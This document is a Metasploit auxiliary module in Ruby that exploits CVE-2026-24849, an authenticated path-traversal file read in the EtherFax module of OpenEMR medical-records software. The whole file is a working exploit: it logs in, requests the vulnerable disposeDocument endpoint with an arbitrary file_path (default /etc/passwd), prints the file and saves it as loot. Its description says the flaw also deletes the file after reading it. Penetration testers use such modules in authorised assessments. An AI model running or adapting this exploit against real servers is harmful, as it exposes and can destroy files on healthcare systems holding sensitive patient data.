##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 7.0.4 Fax/SMS (EtherFax) Authenticated Arbitrary File Read',
        'Description' => %q{
          Authenticated arbitrary file read (path traversal, CWE-22) in the Fax/SMS (EtherFax)
          module of OpenEMR prior to 7.0.4 (CVE-2026-24849). EtherFaxActions::disposeDoc() takes
          the caller-supplied 'file_path' request parameter, checks file_exists(), and passes it
          straight to readfile() with no path canonicalization, allow-listing, or authorization
          check beyond holding a valid session. Any authenticated user can read arbitrary
          server-side files as the web-server user. The Fax/SMS module must be enabled with
          EtherFax (oefax_enable_fax = 3) or RingCentral (1) as the provider. Note that the
          vulnerable handler unlinks the file after reading, so target root-owned files whose
          parent directory is not web-writable (e.g. /etc/passwd).
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'         # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-24849']
        ],
        'DisclosureDate' => 'Jan 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'The base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'The OpenEMR site/instance identifier', 'default']),
        OptString.new('TARGETFILE', [true, 'The absolute path of the remote file to read', '/etc/passwd'])
      ]
    )
  end

  # Confirmation pattern for the disclosed file content (/etc/passwd root line by default)
  CONFIRM_PATTERN = /root:x:0:0/

  # Markers that indicate failure rather than real evidence
  FAIL_MARKERS = [
    'login_screen.php?error=1',
    'login_screen.php',
    'Problem with download',
    'Site ID is missing',
    'session timeout',
    'Session timeout'
  ].freeze

  def site
    datastore['SITE']
  end

  def failure_marker?(body)
    return true if body.nil? || body.empty?

    FAIL_MARKERS.any? { |m| body.include?(m) }
  end

  # Seed a fresh PHP session and return the cookie jar.
  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
      'vars_get' => { 'site' => site }
    )

    unless res
      print_error('No response seeding the login session (interface/login_screen.php)')
      return nil
    end

    cookies = res.get_cookies
    if cookies.nil? || cookies.empty?
      print_error('Failed to obtain a PHP session cookie from login_screen.php')
      return nil
    end

    cookies
  end

  # Authenticate. Returns the finalized cookie jar or nil on failure.
  def login(cookies)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to the login POST (interface/main/main_screen.php)')
      return nil
    end

    location = res.headers['Location'].to_s

    # Detect authentication failure by redirect/body content, never by status code alone.
    if location.include?('login_screen.php') || location.include?('error=1') ||
       (res.body && (res.body.include?('login_screen.php') || res.body.include?('error=1')))
      print_error('Authentication failed - check USERNAME/PASSWORD/SITE')
      return nil
    end

    # Session id rotates after login - refresh the jar.
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    # Two-phase login (OpenEMR 7.0.3+): the session is not authenticated until the
    # main.php?token_main=... redirect is actually fetched.
    unless location.include?('token_main')
      print_error("Login did not return a main.php?token_main redirect (got: #{location.empty? ? 'none' : location})")
      return nil
    end

    final = finalize_session(location, cookies)
    return nil unless final

    cookies = final unless final == true
    cookies
  end

  # Fetch the token_main redirect to finalize the authenticated session.
  def finalize_session(location, cookies)
    uri =
      if location.start_with?('http')
        location
      elsif location.start_with?('/')
        location
      else
        normalize_uri(target_uri.path, 'interface', 'main', location)
      end

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => uri,
      'cookie' => cookies
    )

    unless res
      print_error('No response finalizing the authenticated session (main.php?token_main)')
      return nil
    end

    new_cookies = res.get_cookies
    return new_cookies unless new_cookies.nil? || new_cookies.empty?

    true
  end

  def run
    print_status("Seeding PHP session for site '#{site}'...")
    cookies = seed_session
    return unless cookies

    print_status("Authenticating as '#{datastore['USERNAME']}'...")
    cookies = login(cookies)
    return unless cookies
    print_good('Authenticated and session finalized')

    target_file = datastore['TARGETFILE']
    print_status("Requesting arbitrary file read of '#{target_file}' via the EtherFax disposeDocument action...")

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(
        target_uri.path, 'interface', 'modules', 'custom_modules',
        'oe-module-faxsms', 'index.php'
      ),
      'cookie' => cookies,
      'vars_get' => {
        'site' => site,
        'type' => 'fax',
        '_ACTION_COMMAND' => 'disposeDocument',
        'file_path' => target_file,
        'action' => 'download'
      }
    )

    unless res
      print_error('No response from the vulnerable endpoint')
      return
    end

    body = res.body.to_s

    if failure_marker?(body)
      print_error('Exploit failed - response is a login/session/error page, not disclosed content')
      return
    end

    unless body =~ CONFIRM_PATTERN
      print_error("Exploit did not return the expected file content for '#{target_file}'")
      print_error('Target may be patched (>= 7.0.4) or the Fax/SMS EtherFax module is not enabled')
      return
    end

    print_good("Arbitrary file read confirmed - disclosed contents of '#{target_file}':")
    print_line
    print_line(body.strip)
    print_line

    path = store_loot(
      'openemr.file_read',
      'text/plain',
      datastore['RHOSTS'],
      body,
      File.basename(target_file),
      "OpenEMR CVE-2026-24849 arbitrary file read: #{target_file}"
    )
    print_good("File contents stored in: #{path}")
  end
end